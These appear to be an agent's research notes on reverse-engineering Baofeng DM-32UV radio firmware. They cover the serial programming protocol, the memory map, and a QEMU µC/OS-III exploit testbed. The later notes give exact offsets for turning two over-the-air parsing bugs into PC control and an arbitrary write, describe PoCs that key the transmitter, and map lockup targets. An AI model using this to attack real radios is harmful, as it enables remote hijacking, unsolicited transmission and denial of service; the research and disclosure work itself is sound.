Traced the **reassembler arm + its dispatcher** (where bug#2 lives) — crypto-free, no privacy-flag clear-drop gate seen. Did **not** exhaustively walk every upstream RX branch before the dispatcher, so absence of a clear-drop gate somewhere earlier is not formally proven; nothing on this path suggests one. `csky-elf-objdump` mis-decodes some 32-bit insns as `.long` — addresses/cross-refs trusted over raw decode (consistent with the note-wide tooling caveat). Bench confirmation (set Radio A contact to encrypted-RX, fire the `retries=0` frame clear, `peek 0x3c02e`) would close the last gap empirically. See bug#2 details in FrameReassembler [[dm32-live-injection-findings]] / `DM32_BUG2_RF_WRITE_RECIPE.md`.


---

<a id="doc-firmware-memory-notes-dm32uv-cps-serial-protocol-md"></a>
## Firmware/memory_notes/dm32uv-cps-serial-protocol.md

---
name: dm32uv-cps-serial-protocol
description: DM-32UV CPS serial protocol RESOLVED (2026-11-26) — full codeplug READ works over the digirig with cps_read3.py; the real OEM read needs SYSINFO + 56-V-frames + FF FF FF FF 0C PROGRAM preamble + 6-byte block cmd (52 addr3LE len2LE). Digirig is fine; earlier failures were wrong command format
metadata:
  type: reference
  originSessionId: d736a61b-ba00-4587-9431-8354625c0635
  modified: 2026-11-26T09:04:54.867Z
---

DM-32UV CPS v1.60 (BAOFENG_DM-32UV_CPS_v1.60_20260608.zip, sha256 8541dc78…e095ef895) reverse-
engineered 2026-11-25. Installer is a ZIP-SFX; the CPS proper is entry **16** = native **MFC/C++ PE32**
(no .NET, unlike the RT-4D CPS), ImageBase 0x400000. Disasm with `i686-w64-mingw32-objdump`. Full
writeup: ~/Documents/dm32_mi_research/DM32UV_CPS_PROTOCOL.md.

**Protocol (115200 8N1):** serial prims WritePort@0x48f570(buf,len,retries,flag), ReadPort@0x48f630
(buf,len,timeout), serial obj @0x4e9128. Read routine ~0x449ae0. Sequence: identify `AT+RdCmRsps`
(@0x4e680c) read ≤91B; then `PROGRAM`(@0x4e6164)->0x06; 0x02->14-byte ident; 0x06->0x06;
`52 0A B0 10`->20B 'W'…->0x06; then block loop addr 0..0xf00 step 0x30: send `52 hi lo 30` -> 52B
(`57 hi lo 30`+48 data), store data, 0x06 ack; finally `E`(0x45) exits (radio reboots). 'R'/'W'+addr16+
len block family, like RT-4D's `52 hi lo 5A` but len 0x30 + richer handshake. Strings: PSEARCH@0x4e5ec8,
PASSSTA@0x4e5ec0, PASWORD@0x4e684c, PCTESTM@0x4e54a4.

**On-hardware (over the digirig serial /dev/cu.usbserial-83120), updated 2026-11-25 (supersedes the
"needs a real cable" guess):** the digirig serial FULLY reaches the radio. On a FRESH REBOOT,
`PSEARCH` -> **`06 44 50 35 37 30 55 56`** = `0x06 "DP570UV"` (the authoritative identify reply), with
**DTR and RTS DEASSERTED** (so PTT never keys — no RF risk; RadioFoundry's "no flow control, don't toggle
DTR/RTS" is right). So the "digirig lacks a programming line / needs a real cable" hypothesis is RETRACTED.
The real problem: my **PROGRAM-entry framing hangs the radio** (after which PSEARCH returns nothing until a
power-cycle). Findings: `FF FF FF FF 0C` alone returns `90 98` and is a SEPARATE command, NOT a PROGRAM
prefix; `FF FF FF FF 0C PROGRAM` as one write returns `90 98` then 0x02/0x06/52-reads get nothing and the
radio wedges. RadioFoundry's authoritative sequence (dm32-stock-cps, [[radiofoundry-dm32-hardware-spec]]):
[SUPERSEDED by the AUTHORITATIVE SEQUENCE block below — the `FF FF FF FF 0C` preamble and the 3B-addr/2B-len
read format were WRONG; the CPS binary RE shows bare `PROGRAM` and a 2B-BE-addr/1B-len(0x30) read.] Tools (read-only):
~/Documents/dm32_mi_research/cps_read.py, cps_diag.py, cps_exp.py. All traffic was read-side only (no writes).
Related: [[dm32-stock-aprs-overflow]] (the APRS/addAprsRecord path we were trying to exercise on HW),
[[dm32-mi-rand-flaw]]. Digirig audio = "USB PnP Sound Device" (avfoundation :0); macOS input volume
must be >0 or captures are silent. DM-32 has NO analog APRS and NO squelch/monitor menu option.

**AUTHORITATIVE SEQUENCE from the CPS binary RE (2026-11-25, cps.asm fn 0x449ae0 / PSEARCH 0x44a21f):**
There is **NO `FF FF FF FF 0C` preamble** — that was my mistake that wedged the radio. Open = 115200 8N1;
the CPS asserts DTR+RTS (EscapeCommFunction SETDTR=5,SETRTS=3) once at open, no per-cmd toggling; PurgeComm
RXCLEAR before each write. Flow (each word its own write; retries whole handshake up to 5×):
PSEARCH→`06`+"DP570UV"(8B); PASSSTA→`50 A5 A5` (`50 00 00`=no pw); **"PROGRAM"→`06`**; `02`→**14B ident**;
`06`→`06`; probe **`52 0A B0 10`**→20B (first `57`'W'); `06`→`06`; then block read **`52 AH AL 30`** (addr
16-bit BIG-ENDIAN, len 0x30=48) → **52B = `57 AH AL 30`+48 data**, then `06`→`06`; region walk addr
0x0000→0x0EFF step 0x30 (80 blocks×48B=3840B); exit **`E`(0x45)** then CPS Sleeps 5s. Block WRITE (NOT used)
= `57 AH AL 30`+48data→`06`. ReadPort timeouts 500ms single/ident, 1000ms blocks/AT+RdCmRsps.

**LIVE on hardware (2026-11-25, digirig /dev/cu.usbserial-83120, DTR/RTS DEASSERTED = PTT-safe, fresh boot):**
PSEARCH→`06 DP570UV` ✓; PASSSTA→`50 00 00` (no password) ✓; **PROGRAM→`06` ✓** (bare, no preamble — RE
confirmed); `02`→ident came as 8×`FF` then stragglers; `06`→`06` ✓. Block read then desynced (`90 98`) because
the 14B ident arrived split and a straggler poisoned the next cmd. FIX applied to cps_read.py: drain the full
ident (longer wait) + drain between cmds before the 52-read. Radio wedges on desync → needs a power-cycle;
NEXT attempt needs one reboot then should complete the read. Reader is read-only (no 0x57 writes). Tools:
~/Documents/dm32_mi_research/cps_read.py (authoritative), cps_diag.py, cps_exp.py.

**v049 DIVERGENCE (2026-11-25, extensive live attempts) — the reference protocol does NOT fit this firmware.**
Confirmed working: PSEARCH→`06 DP570UV`, PASSSTA→`50 00 00`, **PROGRAM→`06`** then a **`90 98`** announce;
`0x02`→**`FF×8 90 98`** (10-byte ident, NOT the CPS's expected 14). After that the radio stops ACKing and
**block reads `52 AH AL 30` return 0 bytes** — tried CPS-faithful ordering, strict fixed-count reads,
skip-the-preamble/direct-block-read, explicit drain (reset_input_buffer may not flush on macOS, so cps_read.py
now drains with `while in_waiting: read`), DTR/RTS asserted and deasserted. Each failed read desyncs/wedges the
radio (PSEARCH then silent until power-cycle), so it burned many reboots. CONCLUSION: the v049 read path differs
from CPS v1.41's fn 0x449ae0 (likely a different entry routine / the `90 98` is a status/NAK, or AT+RdCmRsps is
required first even for read). To crack it: capture the REAL Windows-CPS↔radio byte exchange (serial sniffer /
Windows), or deep-RE the v049-specific read routine in cps.exe. PRAGMATIC PATH for the goal (matched-APRS HackRF
reception): get ch-14 color code + time slot + RX group/TG + the radio's DMR ID from the radio menu or the CPS,
and parameterize hackrf/dmr_tx/ directly — no codeplug dump needed.

**DEFINITIVE v049 finding (2026-11-26, HackRF now cabled via 30dB pad; user asked to "fix CPS").**
Re-extracted the CPS (entry 16, embedded ZIP @0x10213) and re-traced read fn 0x449d1e: PROGRAM->1B(06);
0x02->**14B** ident (`cmp $0xe`); 0x06->1B(06); `52 0A B0 10`->**20B**(57'W'); 0x06->1B; block loop
`52 hi lo 30`->**52B**(57…)+0x06, timeouts 500ms handshake / 1000ms blocks. Built new CPS-faithful reader
`~/Documents/dm32_mi_research/cps_read2.py` (FIXED-COUNT reads — the old cps_read.py's quiet-break stopped
the ident at 8B and desynced everything).
LIVE: PSEARCH/PASSSTA/PROGRAM clean & reproducible. `0x02`-> exactly **`FF×8 90 98`** (10B: blank serial +
model 0x9098), NOT the CPS's 14B. After the ident, `0x06` and ALL `52` block reads return **0 bytes**
(1.5s strict). **Line state makes NO difference** — tested none / DTR / DTR+RTS, both from port-open and
asserted post-PROGRAM (PTT inert in program mode, no TX occurred). So it is NOT my framing (that's now
CPS-exact) and NOT a line-hold issue.
TWO live hypotheses: (A) **cable/hardware** — the digirig carries the command/ACK channel but not the
DM-32 programming *data* channel (ident reads line-idle FF, block data can't come through) → needs a genuine
DM-32 side-connector programming cable; (B) **v049-specific routine** — since real CPS v1.60 must drive v049
yet the 0x449ae0 path expects a 14B ident while v049 gives 10B, the v049/model-0x9098 read likely uses a
DIFFERENT routine not yet located (search cps.exe for the 0x9098 dispatch, or serial-sniff the real
Windows CPS↔radio exchange). cps_read2.py will complete the read once the right cable/routine is in hand.
PRAGMATIC UNBLOCK for the overflow bench test (doesn't need the codeplug): read channel 9's mode/CC/timeslot
off the radio menu (or set a known DMR CC1 channel) and point hackrf/dmr_tx at it.

**RESOLVED (2026-11-26) — hypothesis B was right; full codeplug READ now works over the digirig.**
Source: infamy/DM32-Protocol-Spec (OEM CPS capture of DP570UV fw DM32.01.01.046) + dmrconfig emuehlstein/
dmrconfig_dm32 (dm32.c). The v1.60 fn 0x449ae0 path I'd traced (bare PROGRAM / 2B-BE addr / len 0x30 /
14B ident) is LEGACY. REAL OEM read = `cps_read3.py`:
1) PSEARCH->06+DP570UV; PASSSTA->50 00 00; **SYSINFO->06** (I was missing this);
2) **V-frames**: `56 00 00 <hint> <id>` -> `56 <id> <len>`+payload for id 0x0D(hint 0x40),0x01..0x0B,0x0D,
   0x0E,0x0F,0x10. V0A payload=2x u32 LE = config region (0x001000..0x0C8FFF). V01="DM32.01.01.046".
3) `47 00 00 00 00 01` -> 53+5hdr+256B;
4) **PROGRAM with preamble**: `FF FF FF FF 0C`+"PROGRAM" (12B) -> 06 (bare PROGRAM half-enters -> dirty
   FF*8 90 98 ident + dead block reads);
5) `02` -> clean 8B `FF*8` ident; `06` -> 06;
6) **block read 6-byte**: `52 <addr:3 LE> <len:2 LE>` -> `57 <addr:3 LE> <len:2 LE> <data>`, NO ack,
   len up to 0x1000; pace ~120ms/block. Read 819200B config region -> dm32uv_codeplug.bin. RTS/DTR
   deasserted = PTT-safe. **Digirig is fine; the earlier "needs a real cable" conclusion is RETRACTED.**
Channel parse (`chan_parse.py`, infamy 05-DATA-STRUCTURES): bank=block type 0x12 (page+0xFFF byte), 16B
header (count u16 LE @0), 48B records, ch N @ 0x10+(N-1)*48. Freq=packed BCD LE, MHz*100000 (145.975 ->
`00 75 59 14`). byte0x18>>4=mode(0 analog,1 digital); byte0x1D=CC(b3-0)+TS(b4,0=TS1); byte0x1A bit2=APRS-RX.
**Bench radio is actually fw DM32.01.01.046 (NOT .049). Channel 9 = DMR, 145.975 MHz simplex, CC1, TS1,
APRS-RX display OFF.** Tools (durable, read-only): ~/Documents/dm32_mi_research/cps_read3.py, chan_parse.py,
dm32uv_codeplug.bin, dm32uv_channels.txt. WRITE path = mirror (57+addr+len+data -> 06); NOT implemented.


---

<a id="doc-firmware-memory-notes-radiofoundry-dm32-hardware-spec-md"></a>
## Firmware/memory_notes/radiofoundry-dm32-hardware-spec.md

---
name: radiofoundry-dm32-hardware-spec
description: RadioFoundry's authoritative DM-32UV / HR-C7000 hardware + CPS-protocol docs — validates the stock-DM32 RE, corrects the TX-register labels, and gives the real vendor serial read protocol
metadata:
  type: reference
  originSessionId: d736a61b-ba00-4587-9431-8354625c0635
  modified: 2026-11-25T16:32:31.702Z
---

RadioFoundry (open-firmware project) publishes an authoritative, measured HR-C7000 / DM-32UV
hardware reference. Checked 2026-11-25. Vendor-neutral ground truth for the [[dm32-stock-aprs-overflow]]
/ [[dm32-stock-lc-oob]] research. Key pages (es locale, English text):
- Hardware: https://radiofoundry.org/es/docs/spec/hardware-dm32
- Vendor CPS/programming protocol: https://radiofoundry.org/es/docs/spec/dm32-stock-cps
- Others referenced: modem-hrc7000 ("HR_C7000 as a DMR modem"), codec-dm32, crash-log, watchdog,
  gotchas, debuglink, "DMR PA key-up", "DM-32UV stock codeplug" (codeplug offset map).

**VALIDATES the RE:** SoC = Hongruan HR_C7000 (Dahua DH4570), CPU = **C-SKY CK803S** (-mcpu=ck803s,
ELF e_flags 0x21002009). Memory map: Program flash GD25Q80 1MB @ 0x03000000 (bootloader
0x03000000-0x0300BFFF, **APP_BASE 0x0300C000**); **Main SRAM/IRAM 0x00010000-0x00057FFF (288KB) =
data/bss/heap/stacks/RAM-code** — so bug#2's struct 0x3bfd4 and callback slots 0x3e174/0x3e16c are
confirmed real SRAM. Flash-file offset = runtime_addr - 0x0300C000 + 0x100. **Watchdog** (HR_C7000
WDT): overflow → global reset ~20ms (RST_LOAD), confirms the "watchdog-reset DoS" claim for bugs #1/#2.

**CORRECTS a label error in my advisory/PoCs (IMPORTANT):** the RF transmit path is NOT at 0x160009xx.
Per the map: modem/baseband + system registers are at **0x11000000**; the 0x16000000 window is modem
buffer RAM, and **audio-codec byte registers start at 0x160009C0**. So my "TXKEY 0x0301e0ec→0x160009cb
bit5" and "TXPWR 0x0301e0c4→0x160009e5" (used in rop_tx_chain.py and lc_weaponize.py PoC-2b) are
**audio-codec registers, not the RF transmit chain** — the control-flow hijack is unaffected (PC+arg
control can call any routine), but the "keys the transmitter / unsolicited transmission" framing is
wrong and must be corrected. The REAL DMR TX path (from board_rf_safe): modem **LAYER2_TXRX_CTRL** and
**FM_PTT** (0x11000000 block), **DAC channel B** = PA drive/APC bias (0=off, TX value from factory cal
0..4095), **PA-select GPIOs 0x23 (UHF) / 0x37 (VHF)**, audio-PA-enable GPIO 0x35, and the external
**FD6818** transceiver keyed via "Rf_tx_inter (RF TX start)". A genuine RX→TX pivot must target those.

**UNBLOCKS the codeplug read (Option 2) — verified vendor protocol:** K1 jack = UART0, **115200 8N1,
NO flow control**. Any USB-serial cable works (CH340/FTDI both) — the digirig's CH340 is fine (user was
right). Do NOT toggle DTR/RTS during a serial read (on a digirig those key PTT, not the radio UART).
7-byte ASCII command words, each sent alone, wait for the answer:
- PSEARCH → `06` + `DP570UV` (8B; DP570UV = internal model name).
- PROGRAM (enter programming mode): CPS sends `FF FF FF FF 0C PROGRAM`, then `02`, then `06`.
- In PROGRAM mode, 24-bit flat data-flash address space: **Read = `52` <addr 3B big-endian> <len 2B>** →
  returns the data; Write-4KB = `57` <addr 3B> `00 10` + 4096 bytes → `06`. No checksum.
- Codeplug = flash **0x001000-0x0C8FFF**, 200 pages × 4KB, logical block ID in each page's LAST byte;
  calibration = block ID 2 (never write). Password status: PASSSTA → `50` + 2 status bytes (block 4,
  off 0x439); `50 00 00` = no password. (My earlier read fail = missing the `FF FF FF FF 0C` PROGRAM
  preamble + likely DTR/RTS interference, not the digirig.) Settings offsets (DMR ID/color code/slot/
  RX group/APRS) are in the "DM-32UV stock codeplug" page — fetch for the matched-APRS transmit.

**Harness fidelity tooling built from this map (2026-11-25):** `emu/hrc7000_map.py` (authoritative
region map + `classify()`/`is_real_ram()`) and `emu/mmio_trace.py` (single-step tracer that decodes each
ld/st, computes the EA from the live reg file, and classifies it) now label every memory access in the
PoCs by its real region. This caught a real artifact: the harness scratch stacks were at `0x000f0000`/
`0x000e0000`, which are UNMAPPED (SRAM→flash gap) on real silicon — relocated to real IRAM `0x00056000`/
`0x00055000` (both PoCs still PASS). The drain's `0x160009e5` write is now explicitly reported as
audio-codec MMIO (QEMU models it as RAM). Writeup: `emu/HARNESS_FIDELITY.md`.


---

<a id="doc-firmware-memory-notes-ucos3-ck803-playground-md"></a>
## Firmware/memory_notes/ucos3-ck803-playground.md

---
name: ucos3-ck803-playground
description: "Building a µC/OS-III CK803S playground in QEMU (RTOS-accurate proxy for the stock DM-32) — project location, the reversed C-SKY context frame, and the plan"
metadata:
  node_type: memory
  type: project
  originSessionId: d736a61b-ba00-4587-9431-8354625c0635
  modified: 2026-11-30T18:36:36.382Z
---

**Project (user-directed, "do it here"): a µC/OS-III base on CK803S in `qemu-system-cskyv2 -M virt -cpu ck803`**
as an RTOS-ACCURATE playground for APRS / DMR-reassembly / stack-overflow / code-exec experiments matching the
stock Baofeng DM-32 (DM32.01.01.032, DP570UV, which runs **Micrium uC/OS-III** — see [[dm32-stock-aprs-overflow]]).
Rationale: the Open25/RadioFoundry playground is **FreeRTOS**, which diverges from stock exactly where it matters
(task-stack geometry, OS_TCB layout, context switch). A µC/OS-III base models all that like stock.
**CORRECTION (2026-11-29): the stock DM-32 does NOT use the uC-LIB `Mem_Pool` (BadAlloc CVE-2021-26706)
allocator.** Checked the stock binary: its dynamic allocator is a **CUSTOM heap** that tags block headers with
ASCII magics **"POOL" (0x4c4f4f50) / "HEAP" (0x50414548)** (validate @0x0306afcc, stamp @0x0306acb0) — NOT
uC-LIB (no `lib_mem`/`Mem_Pool`/`Mem_Seg` strings). So BadAlloc does NOT apply to the stock radio; it was cited
only as prior-art/context for the writeup, never a DM-32 path. uC-LIB `lib_mem.c` (BadAlloc) is in the cloned
PLAYGROUND sources only. To match STOCK allocation precisely, model the custom POOL/HEAP-magic heap (uC-LIB
Mem_Pool is a fine *representative* allocator but isn't what stock runs). Plan: build the µC/OS-III base, then layer the Open25 APRS/DMR-reassembly + debuglink
on top. It reproduces the stock RTOS *behavior/class*, NOT the stock's exact app addresses (those still come from
the stock image). Location: `~/Documents/dm32_mi_research/ucos3_playground/` (`vendor/` = cloned uC-OS3+uC-CPU+
uC-LIB Apache-2.0; `src/`, `bsp/`; full blueprint + status in `PORT_NOTES.md`).

**No ready C-SKY uC/OS-III port exists** (weston-embedded/uC-OS3 has ARM/ARC/RISC-V/etc., no CSKY) — so we WRITE
one. The stock radio IS a working C-SKY uC/OS-III port = our reference. **REVERSED the stock context switch
(restore @0x03002290/@0x030022fa):** 68-byte (0x44) task frame = **r0-r13 @0x00, r15 @0x38, PSR @0x3C, PC @0x40**;
control regs **cr0=PSR, cr1=VBR, cr2=EPSR, cr4=EPC**; restore = `mtcr PC→cr4; mtcr PSR→cr2; ld.w r15,(sp,0x38);
ldm r0-r13,(sp); addi sp,68; rte`. That's what OSTaskStkInit builds + OSStartHighRdy/trap-handler restore.
> **REFINED 2026-12-03 (live HW, build c5e2572a — authoritative: `DM32_032_LIVE_TARGET_MAP.md` target #5, `EXPLOIT_PRIMITIVES_UCOS.md` §1.6, `dm32-exploit-primitives-ucos.md`, `modded_stock_debuglink/dbg2/AGENT.md`):** the stock restore is **two-stage** — PC-control is at **StkPtr+0x40 (stage-1) AND StkPtr+0x48 (stage-2 `rte` EPC; app tasks resume 0x03067ea6, the clean reversible slot)**, and **+0x34 is r13, NOT the PC**. The TCB-StkPtr → fake-frame pivot is HW-proven (10/10 GPRs + PC) with r4(+0x10)/r6(+0x18) kept cloned. OS_TCB field offsets were also corrected (off by 0x14): StkLimit@+0x08, NamePtr@+0x20, StkBase@+0x24, Entry@+0x28, Prio@+0x37, StkSize@+0x38.
Toolchain: `csky-elf-gcc` at `~/opt/csky-elf`. uC-CPU C-SKY: CPU_SR via psrclr/psrset `ie`, CntLeadZeros=`ff1`.

**EXPLOIT HARNESS BUILT 2026-11-30 (user: "port Open25 bits, redo everything, RX/TX shimmed", 7h autonomous):**
Open25-style DMR/APRS harness re-homed on the uC/OS-III testbed. src/dmr/: rx_shim (inject decoded frames ->
OS_SEM the cds task pends on) + tx_shim (capture TX, not emit) = the ONLY RF-boundary shims (parser code
unaware of QEMU; real-radio port swaps only these). hmem.c = the one byte memcpy (==stock 0x2b338, non-inlined
so callers push r15). aprs.c = bug#1 (staging {u16 len@0,data@+2}=0x3ed78/7a; addAprsRecord 80B sink; clamp-free
classifier). reasm.c = bug#2 (buffer@+90/counter@+0x384/max@+0x38a exact offsets, compile-asserted; 810B counter
self-hijack). cds_task.c = the cds dispatch. Debug: bsp/fault.S+BSP_FaultReport crash oracle (EPC=landed r15),
app.c Pwned() ret2func. `make run` proves: bug#2 counter->0xdeadbf05 (arb write), bug#1 ret2func->Pwned->keys
TX (captured). Full chain shimmed-RX->overflow->chosen PC->TX in uC/OS-III. Real-radio-port path in
src/dmr/README.md (swap shims for modem driver; do NOT flash unattended). commit 1236576.
bug#2 WEAPONIZED too (commit a8b4591): Reasm_ArbWrite + defcb.c (deferred-callback {fn,arg} + SvcTask drain,
= stock 0x3e174/0x03032aa0) -> arb-write sets g_defcb.fn=&Pwned2 -> drain calls it (non-fatal) -> keys TX.
Both bugs reach control flow. **QEMU ACCURACY FIX (user asked, commit d91ec46 in the qemu clone + patch in
ucos3_playground/qemu_patches/):** CSKY had no do_transaction_failed, so the dm32.unassigned region's
MEMTX_DECODE_ERROR was silently dropped -> a wild fetch (corrupted r15) never faulted. Added
csky_cpu_do_transaction_failed -> raises EXCP_CSKY_DATA_ABORT (vec2), EPC=addr for MMU_INST_FETCH. Rebuild:
ninja -C dm32uv-qemu-work/qemu/build qemu-system-cskyv2. NOW the oracle fires for ANY wild jump: a ramp
overflow of addAprsRecord reports vec=2 EPC=0x5b5a5958 -> testbed buffer->r15 offset = 88 (stock = 116).

**STATUS 2026-11-29: PORT WORKS end-to-end** (committed+pushed to origin/main; commits c0530fc/d3d861e/ef30e80).
Board is `-M dm32` (NOT virt). `make run` boots uC/OS-III on CK803S and runs a 2-task sem ping-pong + preemptive
tick to completion. Validated:
- **OSStartHighRdy + OSTaskStkInit** build/restore the reversed 68-byte frame (milestone 1 ✓).
- **Task-level ctx switch** OSSched→OSCtxSw (a bsr-called FUNCTION, NOT a trap — the stock has NO `trap`
  instruction; stock OSCtxSw @0x300225c hand-builds the frame with r15→PC-slot 0x40 + EPSR→0x3c and rte's;
  CORRECTED 2026-11-30 from an earlier trap-0/vector-16 approach we'd introduced) (milestone 2 ✓).
- **Preemptive tick** DW-timer ch0→PIC src1→**CPU vec 33**→OS_CPU_TickISR→OSIntCtxSw; OSTimeDly works (milestone 3 ✓).
- **Stock allocator REVERSED + modeled 1:1** in `src/heap/pool_heap.*` (milestone 4 ✓). It is a SEGMENT-BASED
  **BUMP (sbrk) allocator** (uC/LIB `Mem_Seg` design), NOT a free-list `Mem_Pool`. Stock routines: stamp
  @0x0306acac, bump-core @0x0306ac5c, rem-size/validate @0x0306af84, seg-clear @0x0306b048. Magics tag the
  SEGMENT DESCRIPTOR (PCB @0x45200): POOL 0x4c4f4f50 / HEAP 0x50414548 / **NONE 0x454e4f4e** (cleared).
  Offsets (compile-asserted): magic@0,selfptr@4,base@0x38,cur@0x3c,size@0x40,free@0x44. Alloc=align cur,bump,
  dec free. **NO inline block header, NO free list, NO per-block free** (only whole-segment clear→NONE).
  Bump core (0x306ac5c) VERIFIED instruction-by-instruction: free>=need, then UNSIGNED wrap guards need>=pad,
  need>=size, cur+need>=cur (in that order); model Pool_Alloc replicates all four. Wrapper (Mem_SegAlloc):
  lock→need-calc(0x306abb8)→free check→bump→unlock; errs 10211 overflow/10210 OOM/10000 OK.
  **HEAP EXPLOITABILITY (honest, corrected):** no inline metadata/free list → NO glibc unlink/metadata-WWW, NO
  per-block free (no UAF/double-free); mid-heap overflow = ADJACENT-OBJECT DATA corruption. ONE metadata avenue:
  the default-seg PCB sits IMMEDIATELY AFTER its region (region [0x42a00,0x45200), PCB @0x45200; ptr@0x429fc) —
  a TOP-of-heap overflow reaches the PCB and can corrupt cur(+0x3c)/free(+0x44) → redirect the NEXT alloc
  (CONDITIONAL write primitive, needs the overflowing buffer at the heap top; NOT generic). Testbed reproduces
  this adjacency (region_end==&PCB). Strong primitives remain the STACK overflows (bug#1/#2). (Earlier I wrongly
  said the descriptors were "unreachable" AND an even-earlier model fabricated a free-list unlink — both fixed.)
**WHY THE RADIO LOCKS UP / CAN'T POWER OFF — RTOS/task mechanism (2026-11-30):** stock = uC/OS-III (strings
"uC/OS-III Idle/Tick/Stat/Timer Task" in GD25080ETIG.BIN) with tasks cds (parser, bug site), ShutDown+InputAlter
(power/keys), TmrHnd, menu, rf, gps, sound, usb. Corruption kills the RTOS: bug#1 → cds saved-r15 → bad PC →
fault (VBR@0x10000, table src flash 0x3001f48, vector[0]=0x03001000=reset; initial PSR 0x80000100=S+EE).
**THE FAULT HANDLERS ARE NAKED `br .` INFINITE SPINS** (CONFIRMED: vec2 access-err→0x3001080 `br .`, vec4
illegal→0x3001086 `br .`, etc @0x300107e..0x3001090); faults enter IE-cleared, so the spin runs INTERRUPTS-OFF
→ no tick/scheduler/task → hard lock, no recovery/reset/log. That IS the lockup. Testbed reproduces it exactly
(_cpu_default_handler = same `br .` spin, vectors 1..31 point at it). bug#2 arbitrary write → overwrite any OS_TCB — StkPtr@TCB+0
and OSCtxSw loads SP=*(TCB+0) with NO validation (stock 0x3002270) → next switch loads garbage SP → fault;
same for OSTCBCurPtr/OSRdyList/OSPrioTbl. SCHEDULER GLOBAL CLUSTER mapped: OSTCBCurPtr@0x16e30 (22 refs),
OSTCBHighRdyPtr@0x16e38 (10 refs), more state 0x16e28..0x16e4c (dense @0x16e44); bug#2 write in this ~40B
window → garbage TCB ptr → next switch faults. (Exact power-hold GPIO NOT pinned statically — the shutdown/
UI table region 0x3071e00+ disassembles as data, not code; needs dynamic tracing.) NO watchdog recovery (fw barely touches WDT@0x14010000, 1 ambiguous
ref) → hang is PERMANENT (matches "dead, power-cycled"). Power-off is SOFTWARE (ShutDown/InputAlter reads the
dial's power switch via ADC power-sense, releases the power-hold GPIO) → frozen RTOS → latch stays asserted →
dial does nothing → manual power-cycle. Testbed reproduces this (OS_TCB StkPtr@0, OSCtxSw loads *(TCB+0)
unvalidated, scheduler) so an arbitrary-write PoC can demonstrate corruption→scheduler-death→lockup safely.
**bug#1 + bug#2 geometry nailed (2026-11-30, for faithful PoCs):** bug#1 addAprsRecord @0x03061fdc:
`push r4-r11,r15; subi sp,100`; dest buf=sp+16, len=saved u16 record len (attacker 0-65535), copy=byte memcpy
@0x2b338 (no null-stop/bound); saved r15 at buf+116 -> len>=120 controls PC, bytes 120+ = exec stack shellcode.
bug#2 reassembler @0x03024fd8: struct 0x3bfd4, buffer@+90, uncapped counter@+0x384, buffer->counter=810;
memcpy(buf+counter,frag,size); counter+=size (or counter=(seq>>1)*size) -> OOB; at offset 810 overwrites the
counter -> arbitrary write; max@+0x38a is a bitmap input, NOT a write bound. Both reproducible in the testbed
(same frame conv, no canary, exec stack, byte memcpy). See [[dm32-stock-aprs-overflow]] [[dm32-stock-lc-oob]].
**STACK EXPLOIT 3 PILLARS verified on the testbed (2026-11-30):** (1) frame convention MATCHES stock —
stock addAprsRecord @0x03061fdc = `push r4-r11,r15` (LR saved ABOVE locals) then `subi sp,100`; our
csky-elf-gcc emits the same, so local-buffer overflow → saved r15. (2) NO stack canary (stock prologue has
none; our build no __stack_chk). (3) Executable stack / no-NX EMPIRICALLY CONFIRMED — AppExecProbe wrote a
2-insn stub (0x30AB movi r0,0xAB; 0x783C rts) to a STACK buffer, called it, got 0xAB back (CK803S nommu, no
page NX; QEMU re-translates on write, real HW needs I-cache flush). So overflow PoCs built here are faithful.
**+POOL descriptor full layout (2026-11-30):** created segs carry the FULL field set (verified @0x306b238..424):
bump base/cur/size/free@0x38-0x44 PLUS region-info addr@0x18, end@0x1c(=addr+size-1), size@0x28, name@0x34
(all in the struct, offset-asserted, 12 asserts). KEY: addr/end/size are BOOKKEEPING — the bump bounds use
free@0x44, NOT end@0x1c (the +0x18/+0x1c reads near the allocator are stack locals), so corrupting end does
NOT bypass a bound; descriptor-corruption that matters = cur/free/magic (redirect next alloc) or next/prev
(SegClr WWW). POOL getter @0x306b444 exposes +0x24. RESIDUAL UNCERTAINTIES (low weight, in PORT_NOTES):
created-seg selfptr(+0x04) target ambiguous statically (modeled as self; default=self verified); Mem error
codes not modeled (model returns NULL/ok, error paths safe); default malloc align not pinned (align is a param).
**+Mem_SegCreate + IRQ-mask (2026-11-30):** Pool_SegCreate models the stock's hierarchical heap — carves a
child region OUT of the parent bump ptr (stock @0x306b094), inits it as a POOL seg; children carved
sequentially = ADJACENT regions; all descriptors on one doubly-linked list (links @+0x08/+0x0c); SegClr
splices out (the stock's one metadata unlink). 4 reachable heap avenues (all layout-dependent, none generic):
adjacent-object, cross-segment (next child), top-of-seg→PCB cur/free, descriptor-splice-WWW. IRQ masking: PSR
bit6=IE/bit4=FE/bit8=EE; stock critical mask (0x1018c) clears FE+IE; CPU_IntDis/En + OSStartHighRdy now
clear/set BOTH (were IE-only). offset asserts now 8 (incl next/prev).
**E2E MEMORY AUDIT = SOLID (2026-11-30):** memory map has no overlaps + big headroom (bss→0x12804, 16KB
boot stack); frame identical across all 3 switch paths (68B, r15@0x38/PSR@0x3c/PC@0x40 **[live .032 restore is two-stage: PC also @StkPtr+0x48, +0x34=r13 — see the REFINED note above]**; EPC+4 in trap only,
not IRQ); allocator has 4 overflow guards + crit sections + 6 offset asserts; ISR-stack high-water measured
= 56/1024 B used. Stale refs cleaned. Full boot passes (heap self-test+TCB+ping-pong+tick). Commit 32fe7a2.
**FINAL AUDIT 2026-11-30 (stack+heap 1:1):** Heap family all reversed+modeled incl LOCKING — the stock
allocator runs in a critical section: 0x1018c=CPU_SR_Save (clears PSR bits 4&6), 0x1019c=CPU_SR_Restore,
0x1023c/0x10260=IntDisMeasStart/Stop (stock has CPU_CFG_INT_DIS_MEAS_EN ON), 0x101b4=assert. Model now:
CPU_SR_Save byte-matches 0x1018c; Pool_Alloc/RemSizeGet/SegClr wrap CPU_CRITICAL_ENTER/EXIT. seg-create
(0x306b094) carves sub-segs from the default bump ptr. NO per-block free (enumerated every cur/free writer).
Err codes 10000/10001/10101/10110/10120/10130-2/10210/10211/10215. STACK: the stock IRQ entry @0x1064c saves
the SAME 68-byte frame (subi 68; stm r0-r13; r15@0x38; cr2@0x3c; cr4@0x40) — IDENTICAL to OS_CPU_TickISR; PIC
EOI st.w 4,(0x17000010) identical to BSP_TickClear; task stacks are STATIC arrays (~0x2f000-0x42000, below
heap) = matches. TWO DIVERGENCES (ISR plumbing, documented, NOT yet matched): (1) stock switches SP to a
DEDICATED ISR stack `lrw r14,0x4b4f0` for the ISR body (we run on the task stack); (2) stock uses ONE common
